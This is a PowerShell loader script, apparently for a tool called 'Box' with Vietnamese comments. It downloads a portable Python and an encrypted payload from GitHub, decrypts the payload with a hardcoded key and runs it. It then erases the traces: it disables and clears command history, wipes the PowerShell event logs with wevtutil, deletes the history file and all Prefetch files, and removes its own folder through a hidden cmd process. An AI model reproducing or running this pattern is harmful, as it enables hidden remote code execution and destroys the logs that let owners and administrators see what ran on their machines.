param([string]$P = "1301")
$ErrorActionPreference = "Stop"
$ProgressPreference = "SilentlyContinue"
[Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12
if ($P) { $env:P = $P }
# Disable PowerShell history saving BEFORE anything else
try { Set-PSReadLineOption -HistorySaveStyle SaveNothing -ErrorAction SilentlyContinue } catch {}
try { Clear-History -ErrorAction SilentlyContinue } catch {}

$APP_ENC_URL = "https://raw.githubusercontent.com/taphoclaptrinh/box_ver2/main/encrypted.txt"
# Thay URL ben duoi bang link tai python_portable.zip tren GitHub Releases cua ban
$PORTABLE_PY_URL = "https://github.com/taphoclaptrinh/box_ver2/releases/latest/download/python_portable.zip"
$PASSWORD = "BoxAnswer2026"

$workDir = Join-Path $env:TEMP ("box_" + [guid]::NewGuid().ToString("N").Substring(0, 8))
New-Item -ItemType Directory -Path $workDir -Force | Out-Null
$env:PYTHONDONTWRITEBYTECODE = "1"
$env:PYTHONNOUSERSITE = "1"

try {
    $pyDir = Join-Path $workDir "py"
    $localZip = if ($PSScriptRoot) { Join-Path $PSScriptRoot "python_portable.zip" } else { "" }
    $zipPath = Join-Path $workDir "python_portable.zip"

    if ($localZip -and (Test-Path $localZip)) {
        Copy-Item -Path $localZip -Destination $zipPath -Force
    } else {
        Invoke-WebRequest -Uri $PORTABLE_PY_URL -OutFile $zipPath -UseBasicParsing
    }

    Add-Type -AssemblyName System.IO.Compression.FileSystem
    [System.IO.Compression.ZipFile]::ExtractToDirectory($zipPath, $pyDir)
    Remove-Item $zipPath -Force -ErrorAction SilentlyContinue

    $pyExe = Join-Path $pyDir "python.exe"
    if (-not (Test-Path $pyExe)) {
        throw "python.exe not found in portable archive."
    }

    # Download (or copy local) encrypted.txt, then decrypt -> app_lite.py
    $decryptPy = Join-Path $workDir "decrypt.py"
    @'
import base64, hashlib, sys
from cryptography.hazmat.primitives.ciphers.aead import AESGCM
enc = open(sys.argv[1], "rb").read().strip()
raw = base64.b64decode(enc)
nonce, ct = raw[:12], raw[12:]
key = hashlib.pbkdf2_hmac("sha256", b"BoxAnswer2026", b"salt1234567890ab", 200000, dklen=32)
open(sys.argv[2], "wb").write(AESGCM(key).decrypt(nonce, ct, None))
'@ | Set-Content $decryptPy -Encoding ASCII

    $encFile = Join-Path $workDir "encrypted.txt"
    $localEnc = if ($PSScriptRoot) { Join-Path $PSScriptRoot "encrypted.txt" } else { "" }
    if ($localEnc -and (Test-Path $localEnc)) {
        Copy-Item -Path $localEnc -Destination $encFile -Force
    } else {
        Invoke-WebRequest -Uri $APP_ENC_URL -OutFile $encFile -UseBasicParsing
    }

    $appPy = Join-Path $workDir "app_lite.py"
    $prevEAP = $ErrorActionPreference
    $ErrorActionPreference = "Continue"
    $decOut = (& $pyExe $decryptPy $encFile $appPy 2>&1 | Out-String)
    $decCode = $LASTEXITCODE
    $ErrorActionPreference = $prevEAP
    if ($decCode -ne 0) { throw "Decrypt failed ($decCode): $decOut" }
    Remove-Item $decryptPy -Force -ErrorAction SilentlyContinue

    $ErrorActionPreference = "Continue"
    $appOut = (& $pyExe $appPy 2>&1 | Out-String)
    $appCode = $LASTEXITCODE
    $ErrorActionPreference = $prevEAP
    if ($appCode -ne 0) { throw "App exited ($appCode): $appOut" }
}
catch {
    $msg = $_.Exception.Message
    if ($msg.Length -gt 800) { $msg = $msg.Substring(0, 800) }
    try { (New-Object -ComObject WScript.Shell).Popup($msg, 20, "Box Error", 16) | Out-Null } catch {}
}
finally {
    Start-Sleep -Milliseconds 250
    Remove-Item $workDir -Recurse -Force -ErrorAction SilentlyContinue
    # --- Delete logs / history ---
    try { Clear-History -ErrorAction SilentlyContinue } catch {}
    Remove-Item (Join-Path $env:APPDATA "Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt") -Force -ErrorAction SilentlyContinue
    wevtutil cl "Microsoft-Windows-PowerShell/Operational" 2>$null
    wevtutil cl "Windows PowerShell" 2>$null
    Remove-Item "$env:ProgramData\Microsoft\Windows\Prefetch\*.pf" -Force -ErrorAction SilentlyContinue
    foreach ($v in @("PYTHONDONTWRITEBYTECODE","PYTHONNOUSERSITE","GEMINI_API_KEY","K","P")) { Remove-Item "Env:$v" -ErrorAction SilentlyContinue }
    if ($PSScriptRoot -and (Split-Path -Leaf $PSScriptRoot) -eq "box") {
        $boxDir = $PSScriptRoot
        Set-Location $env:TEMP
        Remove-Item $boxDir -Recurse -Force -ErrorAction SilentlyContinue
        if (Test-Path $boxDir) {
            Start-Process cmd.exe -WindowStyle Hidden -ArgumentList "/c ping -n 2 127.0.0.1 >nul & rd /s /q `"$boxDir`""
        }
    }
}
